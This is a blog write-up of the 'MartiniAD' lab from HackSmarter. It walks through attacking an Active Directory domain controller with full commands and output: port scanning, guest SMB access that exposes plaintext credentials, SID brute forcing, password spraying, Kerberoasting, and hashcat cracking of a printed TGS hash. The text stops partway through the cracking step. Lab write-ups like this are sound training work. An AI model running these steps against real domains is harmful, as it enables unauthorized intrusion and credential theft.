---
title: "HackSmarter: MartiniAD"
description: Full writeup for MartiniAD on HackSmarter
date: 2026-11-13
tags:
  - hacksmarter
  - AD
image: /assets/img/posts/maritiniad/cover.png
difficulty: easy
categories:
  - Writeups
  - HackSmarter
  - AD Exploitation
author: tr3m0x
permalink: /blog/writeups/hsm/martiniad/
published: true
---

## Objective

An adult beverage company, Martini Bars, recently experienced a corporate breach. Its compliance and risk team requested an internal black-box penetration test at one of its branch offices.

The HackSmarter team has been authorized to perform the assessment.

## Initial Access

We were provided with VPN access to the internal network, but no credentials.

## Reconnaissance

### Port scanning

As usual, the first step is port scanning. We were given a single IP address without any credentials.

I prefer using RustScan since it's much faster than running a full Nmap scan directly.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/MaritiniAD]
└─$ sudo rustscan -b 500 -a 10.0.24.40 --ulimit 5000 -- -Pn -sCV -O -oN scan.nmap
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | | .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
I scanned my computer so many times, it thinks we're dating.

[~] The config file is expected to be at "/root/.rustscan.toml"
[~] Automatically increasing ulimit value to 5000.
Open 10.0.24.40:53
Open 10.0.24.40:88
Open 10.0.24.40:135
Open 10.0.24.40:139
Open 10.0.24.40:389
Open 10.0.24.40:445
Open 10.0.24.40:464
Open 10.0.24.40:593
Open 10.0.24.40:636
Open 10.0.24.40:3269
Open 10.0.24.40:3268
Open 10.0.24.40:3389
Open 10.0.24.40:5985
Open 10.0.24.40:9389
Open 10.0.24.40:49664
Open 10.0.24.40:49670
Open 10.0.24.40:49668
Open 10.0.24.40:49671
Open 10.0.24.40:49677
Open 10.0.24.40:49678
Open 10.0.24.40:49697
Open 10.0.24.40:49708
Open 10.0.24.40:57123
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -Pn -sCV -O -oN scan.nmap" on ip 10.0.24.40
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-04 15:06 +0000
NSE: Loaded 158 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 15:06
Completed NSE at 15:06, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 15:06
Completed NSE at 15:06, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 15:06
Completed NSE at 15:06, 0.00s elapsed
mass_dns: Using DNS server 127.0.0.53
Initiating Parallel DNS resolution of 1 host. at 15:06
mass_dns: 0.00s 1/1 [#: 1, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, SY: 0]
Completed Parallel DNS resolution of 1 host. at 15:06, 0.50s elapsed
Initiating SYN Stealth Scan at 15:06
Scanning 10.0.24.40 [23 ports]
Discovered open port 445/tcp on 10.0.24.40
Discovered open port 53/tcp on 10.0.24.40
Discovered open port 135/tcp on 10.0.24.40
Discovered open port 139/tcp on 10.0.24.40
Discovered open port 3389/tcp on 10.0.24.40
Discovered open port 9389/tcp on 10.0.24.40
Discovered open port 5985/tcp on 10.0.24.40
Discovered open port 3268/tcp on 10.0.24.40
Discovered open port 49677/tcp on 10.0.24.40
Discovered open port 57123/tcp on 10.0.24.40
Discovered open port 3269/tcp on 10.0.24.40
Discovered open port 389/tcp on 10.0.24.40
Discovered open port 49678/tcp on 10.0.24.40
Discovered open port 49670/tcp on 10.0.24.40
Discovered open port 49708/tcp on 10.0.24.40
Discovered open port 49668/tcp on 10.0.24.40
Discovered open port 49671/tcp on 10.0.24.40
Discovered open port 88/tcp on 10.0.24.40
Discovered open port 593/tcp on 10.0.24.40
Discovered open port 636/tcp on 10.0.24.40
Discovered open port 464/tcp on 10.0.24.40
Discovered open port 49697/tcp on 10.0.24.40
Discovered open port 49664/tcp on 10.0.24.40
Completed SYN Stealth Scan at 15:06, 0.31s elapsed (23 total ports)
Initiating Service scan at 15:06
Scanning 23 services on 10.0.24.40
Completed Service scan at 15:07, 57.39s elapsed (23 services on 1 host)
Initiating OS detection (try #1) against 10.0.24.40
Retrying OS detection (try #2) against 10.0.24.40
NSE: Script scanning 10.0.24.40.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 15:07
Completed NSE at 15:08, 20.06s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 15:08
Completed NSE at 15:08, 5.98s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 15:08
Completed NSE at 15:08, 0.00s elapsed
Nmap scan report for 10.0.24.40
Host is up, received user-set (0.14s latency).
Scanned at 2026-12-04 15:06:50 UTC for 89s

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-04 15:06:57Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped    syn-ack ttl 126
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped    syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126
|_ssl-date: TLS randomness does not represent time
| rdp-ntlm-info:
|   Target_Name: DRY
|   NetBIOS_Domain_Name: DRY
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: DRY.MARTINI.BARS
|   DNS_Computer_Name: DC01.DRY.MARTINI.BARS
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-04T15:07:53+00:00
| ssl-cert: Subject: commonName=DC01.DRY.MARTINI.BARS
| Issuer: commonName=DC01.DRY.MARTINI.BARS
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-03T14:47:36
| Not valid after:  2027-06-04T14:47:36
| MD5:     3358 4de9 b092 8085 296d 1b08 48f0 ddfc
| SHA-1:   132c a640 5824 8bb9 2cd3 b878 4e13 1517 7c31 28f8
| SHA-256: 76ea 952c 65e7 b424 cc4f 581e 7324 c0c9 bba3 ab73 3fca 4b49 470c cd70 3e3d e62a
| -----BEGIN CERTIFICATE-----
| MIIC7jCCAdagAwIBAgIQGJS+pFlrxo1Ph4Q1dLaQ/jANBgkqhkiG9w0BAQsFADAg
| MR4wHAYDVQQDExVEQzAxLkRSWS5NQVJUSU5JLkJBUlMwHhcNMjYxMjAzMTQ0NzM2
| WhcNMjcwNjA0MTQ0NzM2WjAgMR4wHAYDVQQDExVEQzAxLkRSWS5NQVJUSU5JLkJB
| UlMwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAwggEKAoIBAQCec9e0Y3Y9h4vpvK3p
| MJn4sxydd8VbGXm7NxlVP+3Wd+AFBzYckbxRIB+rfGm4DRbcbutW4LlsrD7xVLab
| 8r9W/yZxJ9QByO/eAufnof1h7FiluwoiI+Qj2xUlYxRJDH/Pl+J2tna/X8gW3sjV
| QLYixuuBe7mFG9TTftxdojhCs44IdbQqWat/7xM99ZVuguafPlLmKpYJ1XZHgMT3
| 6qjihQi9oYJd8HIsTwGoTZrpH0EMC8ZQSatPYutuOBl2YRxWiL4Q+GQt2Rprj7Ry
| s+aWsDAN7ZZyHCkn66PJ/yyqOiQLwJFtuxTw1Ilwgmkrl1e97yonQMAcHlZano8f
| zVmJAgMBAAGjJDAiMBMGA1UdJQQMMAoGCCsGAQUFBwMBMAsGA1UdDwQEAwIEMDAN
| BgkqhkiG9w0BAQsFAAOCAQEAUxcKOJIX/Z584lXui9bS35ZrscKrC0pwXnufgd8P
| XTlUgRY1SawofGfzWWtjyAIhH13R8CFYm2o/2wWOtmH9kTZn3LlzgNmQPiTmVtm2
| rTSg48qxtcN9D7Vom4m1kc4Ym0l3WYMIeRX+fLnI3u1buEfg/1/XigRS9SeTG9ny
| SqS4h9A7i1juE/0PRvD7EE4OftV1rzuNNuPOdA1nH7d1ung95po9DBS/3DGNMZdK
| GPAqXkXLjy2GA01q/gddHNLwUx4ig1i7gtMY7m50tikBbj3ehBROnxGW9GU7RTtm
| GqJpKED60RzpzDbTLN4KoYovJ8ZQMrqs11mkhOzpe6tESQ==
|_-----END CERTIFICATE-----
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49668/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49670/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49671/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49677/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49678/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
49697/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49708/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
57123/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.991%I=7%D=12/4%Time=6B12D716%P=x86_64-pc-linux-gnu%r(T
SF:erminalServerCookie,13,"\\x03\\0\\0\\x13\\x0e\\xd0\\0\\0\\x124\\0\\x02\\?\\x08\\0\\x02
SF:\\0\\0\\0");
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
TCP/IP fingerprint:
SCAN(V=7.991%E=4%D=12/4%OT=53%CT=%CU=%PV=Y%G=N%TM=6B12D763%P=x86_64-pc-linux-gnu)
SEQ(SP=103%GCD=1%ISR=10A%TI=I%TS=A)
SEQ(SP=104%GCD=1%ISR=10B%TI=I%TS=A)
OPS(O1=M510NW8ST11%O2=M510NW8ST11%O3=M510NW8NNT11%O4=M510NW8ST11%O5=M510NW8ST11%O6=M510ST11)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FFFF)
ECN(R=Y%DF=Y%TG=80%W=FFFF%O=M510NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=N)

Uptime guess: 0.015 days (since Fri Dec  4 14:47:23 2026)
TCP Sequence Prediction: Difficulty=260 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 25427/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 2 (port 34285/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 3 (port 14401/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|   Check 4 (port 37235/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
|_clock-skew: mean: 0s, deviation: 0s, median: -1s
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
| smb2-time:
|   date: 2026-12-04T15:07:58
|_  start_date: N/A

NSE: Script Post-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 15:08
Completed NSE at 15:08, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 15:08
Completed NSE at 15:08, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 15:08
Completed NSE at 15:08, 0.00s elapsed
Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 89.19 seconds
           Raw packets sent: 110 (9.622KB) | Rcvd: 59 (3.618KB)
```

The open ports immediately suggest an Active Directory domain controller. Before further enumeration, I generated the Kerberos configuration and hosts file.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/MaritiniAD]
└─$ sudo /home/tr3mox/.local/bin/nxc smb 10.0.24.40 --generate-krb5-file /etc/krb5.conf
SMB         10.0.24.40      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.24.40      445    DC01             [+] krb5 conf saved to: /etc/krb5.conf
SMB         10.0.24.40      445    DC01             [+] Run the following command to use the conf file: export KRB5_CONFIG=/etc/krb5.conf

┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/MaritiniAD]
└─$ sudo /home/tr3mox/.local/bin/nxc smb 10.0.24.40 --generate-hosts-file /etc/hosts
SMB         10.0.24.40      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:False) (Null Auth:True) (DC:True)
```

## SMB Enumeration

With no credentials, I first tested null and Guest authentication.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/MaritiniAD]
└─$ nxc smb 10.0.24.40 -u '' -p '' --shares
SMB         10.0.24.40      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.24.40      445    DC01             [+] DRY.MARTINI.BARS\:
SMB         10.0.24.40      445    DC01             [*] Enumerated shares
SMB         10.0.24.40      445    DC01             Share           Permissions            Remark
SMB         10.0.24.40      445    DC01             -----           -----------            ------
SMB         10.0.24.40      445    DC01             ADMIN$                                 Remote Admin
SMB         10.0.24.40      445    DC01             C$                                     Default share
SMB         10.0.24.40      445    DC01             IPC$                                   Remote IPC
SMB         10.0.24.40      445    DC01             NETLOGON                               Logon server share
SMB         10.0.24.40      445    DC01             notes
SMB         10.0.24.40      445    DC01             SYSVOL                                 Logon server share
```

Null authentication worked, but it did not provide useful access to the shares. The `notes` share looked promising, so I tested Guest authentication.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/MaritiniAD]
└─$ nxc smb 10.0.24.40 -u 'guest' -p '' --shares
SMB         10.0.24.40      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.24.40      445    DC01             [+] DRY.MARTINI.BARS\guest:
SMB         10.0.24.40      445    DC01             [*] Enumerated shares
SMB         10.0.24.40      445    DC01             Share           Permissions            Remark
SMB         10.0.24.40      445    DC01             -----           -----------            ------
SMB         10.0.24.40      445    DC01             ADMIN$                                 Remote Admin
SMB         10.0.24.40      445    DC01             C$                                     Default share
SMB         10.0.24.40      445    DC01             IPC$            READ                   Remote IPC
SMB         10.0.24.40      445    DC01             NETLOGON                               Logon server share
SMB         10.0.24.40      445    DC01             notes           READ,WRITE
SMB         10.0.24.40      445    DC01             SYSVOL                                 Logon server share
```

Guest access gave us read access to `IPC$` and read/write access to `notes`.

`IPC$` exposes named pipes used for Windows RPC communication. Interfaces such as SAMR, LSARPC, and SRVSVC can be used for domain enumeration, depending on the permissions granted by the server.

I started with the non-default `notes` share.

```zsh
└─$ impacket-smbclient guest:@10.0.24.40
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

Password:
Type help for list of commands
# shares
Share Name                Type            Comment
----------------------------------------------------------------------
ADMIN$                    DISK (SPECIAL)  Remote Admin
C$                        DISK (SPECIAL)  Default share
IPC$                      IPC (SPECIAL)   Remote IPC
NETLOGON                  DISK            Logon server share
notes                     DISK
SYSVOL                    DISK            Logon server share
# use notes
# ls
drw-rw-rw-          0  Tue Jan 20 18:11:00 2026 .
drw-rw-rw-          0  Sat Jan 17 16:38:33 2026 ..
-rw-rw-rw-        129  Tue Jan 20 18:11:00 2026 notes.txt
```

The share contained `notes.txt`.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/MaritiniAD]
└─$ cat notes.txt
- Order more gin for lakeside
- Look for an engagement ring
- Check that notes works from Linux Mint

creds
mprice:[REDACTED]
```

We found credentials for `mprice`. I tested them against SMB.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/MaritiniAD]
└─$ nxc smb 10.0.24.40 -u 'mprice' -p '[REDACTED]'
SMB         10.0.24.40      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.24.40      445    DC01             [+] DRY.MARTINI.BARS\mprice:[REDACTED]
```

## RPC Enumeration Through IPC$

Before moving on, I also wanted to demonstrate how `IPC$` could help us enumerate the domain if the notes share had not provided credentials.

Using Impacket's `lookupsid`, we can query the LSARPC interface and enumerate domain SIDs.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/MaritiniAD]
└─$ impacket-lookupsid guest:@10.0.24.40
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

Password:
[*] Brute forcing SIDs at 10.0.24.40
[*] StringBinding ncacn_np:10.0.24.40[\pipe\lsarpc]
[*] Domain SID is: S-1-5-21-3716536509-2861296316-2740169710
498: DRY\Enterprise Read-only Domain Controllers (SidTypeGroup)
500: DRY\Administrator (SidTypeUser)
501: DRY\Guest (SidTypeUser)
502: DRY\krbtgt (SidTypeUser)
512: DRY\Domain Admins (SidTypeGroup)
513: DRY\Domain Users (SidTypeGroup)
514: DRY\Domain Guests (SidTypeGroup)
515: DRY\Domain Computers (SidTypeGroup)
516: DRY\Domain Controllers (SidTypeGroup)
517: DRY\Cert Publishers (SidTypeAlias)
518: DRY\Schema Admins (SidTypeGroup)
519: DRY\Enterprise Admins (SidTypeGroup)
520: DRY\Group Policy Creator Owners (SidTypeGroup)
521: DRY\Read-only Domain Controllers (SidTypeGroup)
522: DRY\Cloneable Domain Controllers (SidTypeGroup)
525: DRY\Protected Users (SidTypeGroup)
526: DRY\Key Admins (SidTypeGroup)
527: DRY\Enterprise Key Admins (SidTypeGroup)
528: DRY\Forest Trust Accounts (SidTypeGroup)
529: DRY\External Trust Accounts (SidTypeGroup)
553: DRY\RAS and IAS Servers (SidTypeAlias)
571: DRY\Allowed RODC Password Replication Group (SidTypeAlias)
572: DRY\Denied RODC Password Replication Group (SidTypeAlias)
1000: DRY\DC01$ (SidTypeUser)
1101: DRY\DnsAdmins (SidTypeAlias)
1102: DRY\DnsUpdateProxy (SidTypeGroup)
1104: DRY\mprice (SidTypeUser)
1105: DRY\athena.t0 (SidTypeUser)
1106: DRY\ATHENA_SVC (SidTypeUser)
```

We identified domain users, groups, and the domain controller computer account. The same kind of enumeration can be performed with `enum4linux` or NetExec's `--rid-brute` option.

## LDAP Enumeration

Since we now have valid credentials, I used NetExec to enumerate domain users and export them to a file.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/MaritiniAD]
└─$ nxc ldap 10.0.24.40 -u 'mprice' -p '[REDACTED]' --users-export users.txt
LDAP        10.0.24.40      389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:Enforced) (channel binding:No TLS cert)
LDAP        10.0.24.40      389    DC01             [+] DRY.MARTINI.BARS\mprice:[REDACTED]
LDAP        10.0.24.40      389    DC01             [*] Enumerated 6 domain users: DRY.MARTINI.BARS
LDAP        10.0.24.40      389    DC01             -Username-                    -Last PW Set-       -BadPW-  -Description-
LDAP        10.0.24.40      389    DC01             Administrator                 2026-01-12 16:00:19 2        Built-in account for administering the computer/domain
LDAP        10.0.24.40      389    DC01             Guest                         <never>             0        Built-in account for guest access to the computer/domain
LDAP        10.0.24.40      389    DC01             krbtgt                        2026-01-17 01:19:20 0        Key Distribution Center Service Account
LDAP        10.0.24.40      389    DC01             mprice                        2026-01-17 16:40:55 0
LDAP        10.0.24.40      389    DC01             athena.t0                     2026-01-20 18:20:44 0
LDAP        10.0.24.40      389    DC01             ATHENA_SVC                    2026-01-20 18:20:32 0
LDAP        10.0.24.40      389    DC01             [*] Writing 6 local users to users.txt
```

The domain contains six users. I tried spraying the initial password across the list, but it was not reused by any other account.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/MaritiniAD]
└─$ nxc ldap 10.0.24.40 -u users.txt -p '[REDACTED]' --continue-on-success
LDAP        10.0.24.40      389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:Enforced) (channel binding:No TLS cert)
LDAP        10.0.24.40      389    DC01             [-] DRY.MARTINI.BARS\Administrator:[REDACTED]
LDAP        10.0.24.40      389    DC01             [-] DRY.MARTINI.BARS\Guest:[REDACTED]
LDAP        10.0.24.40      389    DC01             [-] DRY.MARTINI.BARS\krbtgt:[REDACTED]
LDAP        10.0.24.40      389    DC01             [+] DRY.MARTINI.BARS\mprice:[REDACTED]
LDAP        10.0.24.40      389    DC01             [-] DRY.MARTINI.BARS\athena.t0:[REDACTED]
LDAP        10.0.24.40      389    DC01             [-] DRY.MARTINI.BARS\ATHENA_SVC:[REDACTED]
```

## Kerberoasting

AS-REP roasting did not work, so I moved on to Kerberoasting.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/MaritiniAD]
└─$ nxc ldap 10.0.24.40 -u 'mprice' -p '[REDACTED]' --kerberoasting kerb_hashes.txt
LDAP        10.0.24.40      389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:Enforced) (channel binding:No TLS cert)
LDAP        10.0.24.40      389    DC01             [+] DRY.MARTINI.BARS\mprice:[REDACTED]
LDAP        10.0.24.40      389    DC01             [*] Skipping disabled account: krbtgt
LDAP        10.0.24.40      389    DC01             [*] Total of records returned 1
LDAP        10.0.24.40      389    DC01             [*] sAMAccountName: ATHENA_SVC, memberOf: ['CN=Remote Management Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS', 'CN=Remote Desktop Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS'], pwdLastSet: 2026-01-20 18:20:32.856622, lastLogon: <never>
LDAP        10.0.24.40      389    DC01             $krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTINI.BARS\ATHENA_SVC*$de63165b94d2d9e817360482ce16b825$15cb8fdc7dee15fd208b32234078660edc92f2444b7dea22bad84d34412368596c7916d9053177ee87557bcf32d92a217cba94592dae77eb78b34f50bfbf798779bee20213aaae5c2ef573af45d35f60f7af4fe3c2a53c5a2e2b01d5ef78fecc3d64f142c2cb78635b36319451908b2aca012230c954daeb9e10b50685a575bcd219f9fc2fc46974867ab3e68323c55c76257dbab749cb3d0f3dc3ff4522861d627f52625f0630a49d2a8119d319dd00a944dc41719c8711c83b41b529391ab6600dc9c0c2ee76b03a2e02983be3c3040dd54a197214391033933ef993347e59edbbd1834258210b964c172da1404bf12e236fc7e8ac2969bdd96759910f6235597ad0e7f5e0e26e4ca550b26b0c1a2b7095d3d8d6944b6264a64f1fe000eca6a9f21bdc99a78de9d845a305235ff0553bb4430874808155888de469d2af3f0378145ccef6272d682fbf384f84715ecc2df6a45d19933b810c3b7c7210cba946566ac33266a1596174ece10c4508864f43d10b3b236b4fd90a5b1fbc2ec71045ef23f4c28fb33c37d6e84f46bb875bad02dfbcce48813089130dc07063f333614c2be896229f5353312447be774ec9c3b4485e4d33e4e285ec34dfb18254a7d1605bf9ba25dd6514d9fcf2fdd471ed5c24fd4611a0e4e49b469ed6aea6d6a694e1e0f093a85269f5f1a36919069feb7483cf6fc43d742955e5783bcb1d6420a593ccb4abf676fc8579f322a247ef1ebd3284a05c340d23d7b5a0dda3e867e49814370714a45c68dc93649df496d099c90983d6c612245f39b18d0e37e71ab4e9bb85910394e5bd1aad9695f9f2a76fd138e36fed40f62b9838004386bb042fce8f74ef8b8227949069ceac375f70dfa19d41cca0191fa4a39d8d23530858ab401127e03d1d06620f3d6fbc11c43a081f0cf24256eb83b9b303c40e3004f076a76d4b7c5fb8e3721a9314a1543f5bcd3f95a99a82e2c4ef9e86209f7862c84a123d79a371a2107da0805309c264a7c42919875bdd000bdf81ec0fcc8f5a2a0c0ed794491e3be5c973132eb8839dfeb4558598701037b40d81e3804f4ae3d6dfe7618e8e363450635f453dc5e8a5326db7fe05e29a89c3de279d391b05eb68c0efeccdd4e42e3011c06ed18cd07001add80f345b334544f4f88a3c0763a906718a437bfce5239243731f2af48f89f5ca3f51f219bd7add40a4991d91a5fa41634a8053da47ae03e899167c7a9bef15e505baf6620f5aaa0a2741e5aad3d562fee9d3daed04c84cdd93ad06d20da5dacab6a166945feeaae1247751a208f3caba0ade8423375a2b87bb91b308427bbe2639d551f9fb1127e06969de1690268ae5e23251997826da77830646085939541e01816ea513f30195a5cd406343015961ced2c21deddff9fca1201b7d1eab026a7fb3815cd6913679da476ad8cf23ed47eeacf0c4879c8232784cbd304f9d778fcf82660929c63b2d497be2bb0103f717683a626dcf1efb76aa8a38466ef73b13
```

The account `ATHENA_SVC` has an SPN and returned a Kerberos TGS hash using etype 23. I saved it for offline cracking.

## Cracking the TGS

I used Hashcat to crack the extracted ticket. It automatically identified mode `13100`, Kerberos 5 TGS-REP etype 23.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/MaritiniAD]
└─$ hashcat '$krb5tgs$23$[REDACTED]' /usr/share/wordlists/rockyou.txt
hashcat (v7.1.2) starting in autodetect mode

Successfully initialized the NVIDIA main driver CUDA runtime library.

Failed to initialize NVIDIA RTC library.

* Device #1: CUDA SDK Toolkit not installed or incorrectly installed.
             CUDA SDK Toolkit required for proper device support and utilization.
             For more information, see: https://hashcat.net/faq/wrongdriver
             Falling back to OpenCL runtime.

nvmlDeviceGetFanSpeed(): Not Supported

OpenCL API (OpenCL 3.0 CUDA 13.2.88) - Platform #1 [NVIDIA Corporation]
=======================================================================
* Device #01: NVIDIA GeForce RTX 3060 Laptop GPU, 5806/5806 MB (1451 MB allocatable), 30MCU

Hash-mode was not specified with -m. Attempting to auto-detect hash mode.
The following mode was auto-detected as the only one matching your input hash:

13100 | Kerberos 5, etype 23, TGS-REP | Network Protocol

NOTE: Auto-detect is best effort. The correct hash-mode is NOT guaranteed!
Do NOT report auto-detect issues unless you are certain of the hash type.

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 775 MB (7145 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

$krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTINI.BARS\ATHENA_SVC*$de63165b94d2d9e817360482ce16b825$15cb8fdc7dee15fd208b32234078660edc92f2444b7dea22bad84d34412368596c7916d9053177ee87557bcf32d92a217cba94592dae77eb78b34f50bfbf798779bee20213aaae5c2ef573af45d35f60f7af4fe3c2a53c5a2e2b01d5ef78fecc3d64f142c2cb78635b36319451908b2aca012230c954daeb9e10b50685a575bcd219f9fc2fc46974867ab3e68323c55c76257dbab749cb3d0f3dc3ff4522861d627f52625f0630a49d2a8119d319dd00a944dc41719c8711c83b41b529391ab6600dc9c0c2ee76b03a2e02983be3c3040dd54a197214391033933ef993347e59edbbd1834258210b964c172da1404bf12e236fc7e8ac2969bdd96759910f6235597ad0e7f5e0e26e4ca550b26b0c1a2b7095d3d8d6944b6264a64f1fe000eca6a9f21bdc99a78de9d845a305235ff0553bb4430874808155888de469d2af3f0378145ccef6272d682fbf384f84715ecc2df6a45d19933b810c3b7c7210cba946566ac33266a1596174ece10c4508864f43d10b3b236b4fd90a5b1fbc2ec71045ef23f4c28fb33c37d6e84f46bb875bad02dfbcce48813089130dc07063f333614c2be896229f5353312447be774ec9c3b4485e4d33e4e285ec34dfb18254a7d1605bf9ba25dd6514d9fcf2fdd471ed5c24fd4611a0e4e49b469ed6aea6d6a694e1e0f093a85269f5f1a36919069feb7483cf6fc43d742955e5783bcb1d6420a593ccb4abf676fc8579f322a247ef1ebd3284a05c340d23d7b5a0dda3e867e49814370714a45c68dc93649df496d099c90983d6c612245f39b18d0e37e71ab4e9bb85910394e5bd1aad9695f9f2a76fd138e